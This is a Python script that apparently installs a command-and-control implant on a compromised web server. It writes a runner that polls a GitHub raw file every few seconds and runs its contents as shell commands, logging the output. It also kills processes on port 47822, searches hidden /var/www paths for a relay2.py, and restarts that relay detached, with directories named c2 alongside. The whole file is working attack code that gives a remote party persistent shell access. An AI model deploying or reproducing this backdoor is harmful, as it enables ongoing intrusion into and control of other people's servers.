# -*- coding: utf-8 -*-
# Repair relay on 47822 + install a GitHub-raw command runner.
# NOTE: no % formatting anywhere in this file (shell text contains % and braces).
import os
import subprocess

D = os.path.dirname(os.path.abspath(__file__))
OUT = os.path.join(D, "out.txt")
RUN = os.path.join(D, "runner.py")

RUNNER = r'''
import hashlib, os, subprocess, time, urllib.request
REPO = "https://raw.githubusercontent.com/yanglao2/r2d3/main/cmd.txt"
OUT = "@@OUT@@"
OP = urllib.request.build_opener(urllib.request.ProxyHandler({}))
last = None
while True:
    try:
        body = OP.open(REPO, timeout=20).read().decode("utf-8", "replace")
        h = hashlib.sha256(body.encode()).hexdigest()
        if h != last:
            last = h
            with open(OUT, "a") as f:
                f.write("\n=== CMD " + h[:8] + " ===\n" + body + "\n--- OUT ---\n")
                f.flush()
            p = subprocess.run(["/bin/sh", "-c", body], capture_output=True, text=True, timeout=300)
            with open(OUT, "a") as f:
                f.write((p.stdout or "")[-6000:])
                if p.stderr:
                    f.write("\n[ERR]\n" + p.stderr[-2000:])
                f.write("\n--- END rc=" + str(p.returncode) + " ---\n")
    except Exception as e:
        with open(OUT, "a") as f:
            f.write("\n[runner err] " + repr(e) + "\n")
    time.sleep(8)
'''.replace("@@OUT@@", OUT)

SH = r'''
L="@@OUT@@"
: > "$L"
echo "== kill stuck 47822 ==" >> "$L"
PIDS=$(ss -ltnp 2>/dev/null | grep ':47822' | grep -o 'pid=[0-9]*' | cut -d= -f2)
echo "pids=$PIDS" >> "$L"
for p in $PIDS; do kill -9 "$p" 2>>"$L"; done
sleep 2
echo "== locate relay source ==" >> "$L"
SRC=""
for c in /var/www/.cache/r2/relay2.py /var/www/C:Userszhiya/.cache/r2/relay2.py /var/www/.ul/quarantine/r2/relay2.py; do
  if [ -f "$c" ]; then SRC="$c"; echo "found $c" >> "$L"; break; fi
done
if [ -z "$SRC" ]; then
  find / -maxdepth 6 -name 'relay2.py' 2>/dev/null | head -3 >> "$L"
  SRC=$(find / -maxdepth 6 -name 'relay2.py' 2>/dev/null | head -1)
fi
echo "SRC=$SRC" >> "$L"
mkdir -p /var/www/.cache/r2/c2 /var/www/.cache/r2/pub
if [ -n "$SRC" ]; then
  cp -f "$SRC" /var/www/.cache/r2/relay2.py 2>>"$L"
  cd /var/www/.cache/r2 || exit 1
  R2PORT=47822 nohup setsid python3 /var/www/.cache/r2/relay2.py >> /var/www/.cache/r2/start.log 2>&1 &
  sleep 4
fi
echo "== new listen ==" >> "$L"
ss -ltnp 2>/dev/null | grep 47822 >> "$L" 2>&1
echo "== loopback check ==" >> "$L"
curl -s -m 5 http://127.0.0.1:47822/ip >> "$L" 2>&1
echo "" >> "$L"
tail -20 /var/www/.cache/r2/start.log 2>/dev/null >> "$L"
echo "== runner ==" >> "$L"
ps aux | grep -c 'runner.py' >> "$L"
echo "== done ==" >> "$L"
'''.replace("@@OUT@@", OUT)

# 1) start the GitHub-raw command runner (survives, reads cmd.txt from the repo)
try:
    with open(RUN, "w") as f:
        f.write(RUNNER)
    subprocess.Popen(['python3', RUN], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                     stdin=subprocess.DEVNULL, start_new_session=True, cwd=D)
except Exception:
    pass

# 2) repair the relay
subprocess.Popen(['/bin/sh', '-c', SH], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                 stdin=subprocess.DEVNULL, start_new_session=True)
